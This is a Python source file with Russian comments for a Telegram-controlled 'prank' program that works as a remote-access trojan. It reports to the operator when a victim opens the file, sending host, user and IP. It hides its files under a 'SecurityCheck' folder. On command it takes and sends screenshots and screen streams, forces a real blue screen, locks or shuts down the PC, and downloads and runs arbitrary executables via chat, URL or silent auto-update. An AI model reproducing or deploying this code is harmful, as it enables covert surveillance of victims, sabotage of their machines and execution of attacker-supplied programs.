# -*- coding: utf-8 -*-
"""
Telegram-пульт для prank_bsod.

Бот работает через long polling (никаких портов и пробросов на роутере).
Доступ — по белому списку chat_id: первый, кто напишет, запоминается и только
он получает управление. Список хранится в allowed_chats.txt рядом с программой.

Все действия с интерфейсом выполняются через `ui` (AppBridge) - он сам
перекидывает вызовы в поток Tkinter, потому что Tkinter не потокобезопасен.
"""

import io
import json
import os
import platform
import socket
import sys
import threading
import time
import traceback

import requests
from PIL import Image

MAX_WIDTH = 1600          # ужимаем скриншот перед отправкой
JPEG_QUALITY = 80
POLL_TIMEOUT = 25
MAX_PHOTO_MB = 9.5
HEARTBEAT_MIN = 30        # раз в полчаса "я на связи", чтобы видеть, что не умер
PROBE_TIMEOUT = 6         # сколько ждём ответа при проверке канала
FAILS_BEFORE_REPROBE = 4  # столько сбоев подряд и ищем новый канал

# Каналы до Bot API по порядку. Официальный, затем зеркала/свой прокси.
API_BASES = ["https://api.telegram.org"]

KEYBOARD = {
    "inline_keyboard": [
        [{"text": "📸 Скриншот", "callback_data": "shoot"},
         {"text": "🎥 Трансляция", "callback_data": "live"}],
        [{"text": "💙 Фейковый BSOD", "callback_data": "fakebsod"},
         {"text": "🔴 Настоящий BSOD", "callback_data": "bsod"}],
        [{"text": "🔒 Заблокировать", "callback_data": "lock"},
         {"text": "💬 Сообщение", "callback_data": "say"}],
        [{"text": "🎵 Рикролл", "callback_data": "rick"},
         {"text": "ℹ️ Инфо", "callback_data": "info"}],
        [{"text": "⬆️ Обновить", "callback_data": "update"},
         {"text": "🚪 Выйти из приложения", "callback_data": "quit"}],
        [{"text": "⏻ Выключить", "callback_data": "shutdown"}],
    ]
}

HELP = (
    "Пульт на связи.\n\n"
    "Кнопки ниже — основные действия. Текстом:\n"
    "/screen — скриншот\n"
    "/live — несколько кадров подряд\n"
    "/say текст — показать сообщение на экране\n"
    "/fakebsod — фейковый синий экран\n"
    "/bsod — настоящий BSOD\n"
    "/lock — заблокировать Windows\n"
    "/rick — открыть рикролл\n"
    "/info — что за машина\n"
    "/shutdown — выключить компьютер\n"
    "/update — пришли новый .exe файлом, я обновлюсь сам\n"
    "/version — версия приложения\n"
    "/panel — ссылка на веб-пульт\n"
    "/quit — закрыть приложение\n"
    "/id — мой chat_id"
)


def _config_dir():
    """Служебные файлы в профиле пользователя, а не рядом с exe:
    exe можно запускать из Downloads, флешки или папки только для чтения."""
    base = os.environ.get("LOCALAPPDATA") or os.path.expanduser("~")
    path = os.path.join(base, "SecurityCheck")
    try:
        os.makedirs(path, exist_ok=True)
    except OSError:
        pass
    return path


def _allowed_path():
    return os.path.join(_config_dir(), "allowed_chats.txt")


def load_allowed():
    try:
        with open(_allowed_path(), "r", encoding="utf-8") as f:
            return {int(line.strip()) for line in f if line.strip()}
    except (OSError, ValueError):
        return set()


def save_allowed(ids):
    try:
        with open(_allowed_path(), "w", encoding="utf-8") as f:
            f.write("\n".join(str(i) for i in sorted(ids)))
    except OSError:
        pass


def _ver_tuple(text):
    parts = []
    for bit in str(text).replace("-", ".").split("."):
        parts.append(int(bit) if bit.isdigit() else 0)
    return tuple(parts)


class TelegramRemote:
    def __init__(self, token, ui, admin_id=0, api_base="", version="", update_url="",
                 panel_url=""):
        self.token = token
        self.ui = ui
        self.base = None
        self.api_base = (api_base or "").strip().rstrip("/")
        self.admin_id = admin_id
        self.version = version
        self.update_url = (update_url or "").strip()
        self.panel_url = panel_url
        self.allowed = load_allowed()
        if admin_id:
            # владелец вшит при сборке - его чат нельзя "перебить" первым сообщением
            self.allowed.add(admin_id)
            save_allowed(self.allowed)

        self._stop = threading.Event()
        self._thread = None
        self._shot_lock = threading.Lock()
        self._live_lock = threading.Lock()
        self._session = requests.Session()

    # --- транспорт ---

    def log(self, message):
        line = f"{time.strftime('%d.%m %H:%M:%S')}  {message}\n"
        try:
            with open(os.path.join(_config_dir(), "log.txt"), "a", encoding="utf-8") as f:
                f.write(line)
        except OSError:
            pass

    def _candidates(self):
        bases = list(API_BASES)
        if self.api_base and self.api_base not in bases:
            bases.insert(0, self.api_base)
        return bases

    def _probe(self):
        """Перебрать каналы и запомнить первый живой."""
        for base in self._candidates():
            try:
                r = self._session.get(f"{base}/bot{self.token}/getMe",
                                      timeout=PROBE_TIMEOUT)
                if r.status_code == 200 and r.json().get("ok"):
                    if base != self.base:
                        self.log(f"канал выбран: {base}")
                    self.base = base
                    return True
                self.log(f"канал {base}: HTTP {r.status_code}")
            except Exception as e:
                self.log(f"канал {base} недоступен: {type(e).__name__}")
        self.log("живых каналов нет")
        return False

    def _url(self, method):
        base = self.base or (self._candidates()[0] if self._candidates() else
                             "https://api.telegram.org")
        return f"{base}/bot{self.token}/{method}"

    def _call(self, method, timeout=POLL_TIMEOUT, **kwargs):
        r = self._session.post(self._url(method), timeout=timeout, **kwargs)
        try:
            return r.json()
        except ValueError:
            return {"ok": False, "description": r.text[:300]}

    def send(self, text, keyboard=False, chat_id=None):
        cid = chat_id or self.ui.last_chat
        if not cid:
            return
        payload = {"chat_id": cid, "text": text, "disable_web_page_preview": True}
        if keyboard:
            payload["reply_markup"] = json.dumps(KEYBOARD)
        try:
            self._call("sendMessage", timeout=20, data=payload)
        except requests.RequestException:
            pass

    def notify(self, text, keyboard=False):
        """Разослать всем разрешённым чатам (не зависит от последнего)."""
        if not self.allowed:
            return
        for cid in list(self.allowed):
            self.send(text, keyboard=keyboard, chat_id=cid)

    def announce_start(self):
        """«Человек в сети»: кто, где, с какого адреса."""
        if not self.allowed:
            return
        self.notify(
            "🟢 Запущено. Кто-то открыл файл.\n"
            f"Версия: {self.version}\n"
            f"Веб-пульт: {self.panel_url}\n"
            f"{self._info()}\n"
            f"Время: {time.strftime('%d.%m.%Y %H:%M')}",
            keyboard=True,
        )

    # --- запуск/остановка ---

    def start(self):
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        print("[bot] запущен")

    def stop(self):
        self._stop.set()

    def _loop(self):
        # Ищем рабочий канал до победного: без него дальше смысла нет.
        while not self._stop.is_set() and not self._probe():
            time.sleep(15)
        if self._stop.is_set():
            return

        try:
            self._session.get(self._url("deleteWebhook"),
                              params={"drop_pending_updates": "false"}, timeout=15)
        except requests.RequestException:
            pass
        self.announce_start()
        if self.update_url:
            threading.Thread(target=self._auto_update, daemon=True).start()
        next_beat = time.time() + HEARTBEAT_MIN * 60
        offset = None
        backoff = 3
        fails = 0
        while not self._stop.is_set():
            if time.time() >= next_beat:
                self.notify(f"🟢 Всё ещё в сети — {time.strftime('%H:%M')}")
                next_beat = time.time() + HEARTBEAT_MIN * 60
            try:
                params = {"timeout": POLL_TIMEOUT, "allowed_updates": '["message","callback_query"]'}
                if offset:
                    params["offset"] = offset
                r = self._session.get(self._url("getUpdates"), params=params,
                                      timeout=POLL_TIMEOUT + 10)
                data = r.json()
                if not data.get("ok"):
                    fails += 1
                    time.sleep(backoff)
                    continue
                backoff = 3
                fails = 0
                for upd in data.get("result", []):
                    offset = upd["update_id"] + 1
                    try:
                        self._handle(upd)
                    except Exception:
                        traceback.print_exc()
            except requests.RequestException:
                fails += 1
                time.sleep(backoff)
                backoff = min(backoff * 2, 60)
            except Exception:
                traceback.print_exc()
                time.sleep(backoff)
            if fails >= FAILS_BEFORE_REPROBE:
                fails = 0
                self.backoff_note()
                while not self._stop.is_set() and not self._probe():
                    time.sleep(20)

    def backoff_note(self):
        self.log("серия сбоев, перепроверяю каналы")

    # --- обработка ---

    def _handle(self, upd):
        if "callback_query" in upd:
            cb = upd["callback_query"]
            cid = cb["message"]["chat"]["id"]
            if not self._authorized(cid):
                self._call("answerCallbackQuery", timeout=10,
                           data={"callback_query_id": cb["id"],
                                 "text": "Нет доступа", "show_alert": True})
                return
            self._call("answerCallbackQuery", timeout=10,
                       data={"callback_query_id": cb["id"]})
            self._action(cb.get("data", ""), cid)
            return

        msg = upd.get("message") or {}
        chat = msg.get("chat") or {}
        if chat.get("type") != "private":
            return
        cid = chat.get("id")
        if cid is None:
            return
        if not self._authorized(cid):
            return
        doc = msg.get("document")
        if doc:
            self.ui.last_chat = cid
            self._document(doc, cid)
            return
        self._text((msg.get("text") or "").strip(), cid)

    def _authorized(self, cid):
        if cid in self.allowed:
            return True
        if not self.allowed:
            # первый запуск: привязываемся к первому написавшему
            self.allowed.add(cid)
            save_allowed(self.allowed)
            self.ui.last_chat = cid
            self.send("🔐 Привязался к этому чату. Теперь управлять могу только я.\n"
                      "Другим вход закрыт — список в allowed_chats.txt", keyboard=True, chat_id=cid)
            return True
        self._call("sendMessage", timeout=20,
                   data={"chat_id": cid, "text": "⛔ Нет доступа."})
        return False

    def _text(self, text, cid):
        self.ui.last_chat = cid
        if not text.startswith("/"):
            self.ui.show_text(text)
            self.send("Показал на экране.")
            return

        cmd, _, arg = text.partition(" ")
        cmd = cmd.lower().split("@")[0]

        if cmd in ("/start", "/menu", "/help"):
            self.send(HELP, keyboard=True)
        elif cmd == "/id":
            self.send(f"chat_id: `{cid}`")
        elif cmd == "/screen":
            self.send_screen(cid)
        elif cmd == "/live":
            self.start_live(cid)
        elif cmd == "/say":
            if arg.strip():
                self.ui.show_text(arg.strip())
                self.send("Показал на экране.")
            else:
                self.send("Напиши: /say твой текст")
        elif cmd == "/fakebsod":
            self._action("fakebsod", cid)
        elif cmd == "/bsod":
            self._action("bsod", cid)
        elif cmd == "/lock":
            self._action("lock", cid)
        elif cmd == "/rick":
            self._action("rick", cid)
        elif cmd == "/info":
            self._action("info", cid)
        elif cmd == "/shutdown":
            self._action("shutdown", cid)
        elif cmd == "/update":
            if arg.strip().startswith(("http://", "https://")):
                self.send("⬆️ Скачиваю обновление по ссылке...")
                threading.Thread(
                    target=self._update_from_url, args=(arg.strip(),), daemon=True
                ).start()
            else:
                self._action("update", cid)
        elif cmd == "/version":
            self.send(f"Версия: {self.version or '?'}")
        elif cmd == "/panel":
            self.send(self.panel_url or "Веб-пульт не вшит в эту сборку.")
        elif cmd == "/quit":
            self._action("quit", cid)
        else:
            self.send("Не знаю такую команду. /help")

    def _document(self, doc, cid):
        """Новый exe прислан боту - скачать и передать приложению."""
        if self.admin_id and cid != self.admin_id:
            self.send("Обновлять может только владелец.")
            return
        name = (doc.get("file_name") or "").lower()
        if not name.endswith(".exe"):
            self.send("Нужен файл .exe.")
            return
        # Bot API отдаёт ботам файлы только до 20 МБ
        if (doc.get("file_size") or 0) > 19 * 1024 * 1024:
            self.send(
                "Файл больше 19 МБ — Telegram не отдаст его боту.\n"
                "Пришли ссылку: /update https://..."
            )
            return

        def worker():
            try:
                meta = self._session.get(
                    self._url("getFile"), params={"file_id": doc["file_id"]},
                    timeout=25,
                ).json()
                if not meta.get("ok"):
                    raise RuntimeError(meta.get("description", "getFile"))
                file_path = meta["result"]["file_path"]
                base = self.base or "https://api.telegram.org"
                r = self._session.get(
                    f"{base}/file/bot{self.token}/{file_path}", timeout=120
                )
                self._install_bytes(r.content)
            except Exception as e:
                self.log(f"ошибка обновления: {e!r}")
                self.send(f"❌ Не смог обновить: {e}")

        threading.Thread(target=worker, daemon=True).start()

    def _install_bytes(self, data):
        if not data.startswith(b"MZ") or len(data) < 1024 * 1024:
            raise RuntimeError("файл не похож на exe")
        dst = os.path.join(_config_dir(), "update.exe")
        with open(dst, "wb") as f:
            f.write(data)
        self.log(f"обновление получено: {len(data)} байт")
        self.send(f"✅ Обновление {len(data) / 1048576:.1f} МБ готово. Перезапускаюсь...")
        self.ui.install_update(dst)

    def _update_from_url(self, url):
        try:
            r = self._session.get(url, timeout=180, allow_redirects=True)
            r.raise_for_status()
            self._install_bytes(r.content)
        except Exception as e:
            self.log(f"ошибка обновления по ссылке: {e!r}")
            self.send(f"❌ Не смог скачать: {e}")

    def _auto_update(self):
        """Тихая проверка UPDATE_URL: JSON вида {"version":"1.0.1","url":"..."}."""
        try:
            r = self._session.get(self.update_url, timeout=20)
            r.raise_for_status()
            info = r.json()
            new_ver = str(info.get("version") or "")
            url = str(info.get("url") or "")
            if not url or _ver_tuple(new_ver) <= _ver_tuple(self.version):
                return
            self.log(f"найдено обновление {new_ver}")
            self.notify(f"⬆️ Нашёл обновление {new_ver}. Устанавливаю...")
            r = self._session.get(url, timeout=180, allow_redirects=True)
            r.raise_for_status()
            self._install_bytes(r.content)
        except Exception as e:
            self.log(f"автообновление: {e!r}")

    def _action(self, data, cid):
        self.ui.last_chat = cid

        if data == "shoot":
            self.send_screen(cid)
        elif data == "live":
            self.start_live(cid)
        elif data == "fakebsod":
            self.ui.fake_bsod()
            self.send("💙 Фейковый BSOD показан.")
        elif data == "bsod":
            self.send("🔴 Ухожу в настоящий синий экран. Держись.")
            time.sleep(1.2)
            self.ui.real_bsod()
        elif data == "lock":
            self.ui.lock()
            self.send("🔒 Заблокировал.")
        elif data == "rick":
            self.ui.rick()
            self.send("🎵 Открыл.")
        elif data == "info":
            self.send(self._info())
        elif data == "say":
            self.send("Напиши: /say твой текст")
        elif data == "shutdown":
            self.send("⏻ Выключаю компьютер.")
            self.ui.shutdown()
        elif data == "update":
            self.send(
                "⬆️ Пришли новый .exe файл (до 19 МБ) или ссылку:\n"
                "/update https://..."
            )
        elif data == "quit":
            self.ui.quit()
        else:
            self.send("Хм, кнопка без действия.")

    # --- скриншоты ---

    def _grab(self):
        from PIL import ImageGrab
        with self._shot_lock:
            img = ImageGrab.grab(all_screens=True)
        if img.mode != "RGB":
            img = img.convert("RGB")
        if img.width > MAX_WIDTH:
            h = round(img.height * MAX_WIDTH / img.width)
            img = img.resize((MAX_WIDTH, h), Image.LANCZOS)
        buf = io.BytesIO()
        img.save(buf, "JPEG", quality=JPEG_QUALITY, optimize=True)
        data = buf.getvalue()
        if len(data) > MAX_PHOTO_MB * 1024 * 1024:
            img = img.resize((img.width // 2, img.height // 2), Image.LANCZOS)
            buf = io.BytesIO()
            img.save(buf, "JPEG", quality=65, optimize=True)
            data = buf.getvalue()
        return data

    def send_screen(self, cid=None):
        try:
            data = self._grab()
        except Exception as e:
            self.send(f"Не смог снять экран: {e}")
            return
        try:
            self._call("sendPhoto", timeout=45,
                       data={"chat_id": cid or self.ui.last_chat,
                             "caption": time.strftime("%H:%M:%S")},
                       files={"photo": ("screen.jpg", data, "image/jpeg")})
        except requests.RequestException as e:
            self.send(f"Скриншот не ушёл: {e}")

    def start_live(self, cid=None, frames=6, period=1.3):
        if self._live_lock.locked():
            self.send("Трансляция уже идёт.")
            return

        def worker(cid=cid, frames=frames):
            with self._live_lock:
                for _ in range(frames):
                    if self._stop.is_set():
                        return
                    self.send_screen(cid)
                    time.sleep(period)
                self.send("Трансляция закончена.")

        threading.Thread(target=worker, daemon=True).start()
        self.send(f"🎥 Запускаю {frames} кадров.")

    # --- прочее ---

    def _info(self):
        try:
            ip = socket.gethostbyname(socket.gethostname())
        except OSError:
            ip = "?"
        return (
            f"Хост: {socket.gethostname()}\n"
            f"Пользователь: {os.environ.get('USERNAME', '?')}\n"
            f"ОС: {platform.platform()}\n"
            f"IP: {ip}\n"
            f"Трансляции: {'идёт' if self._live_lock.locked() else 'нет'}"
        )
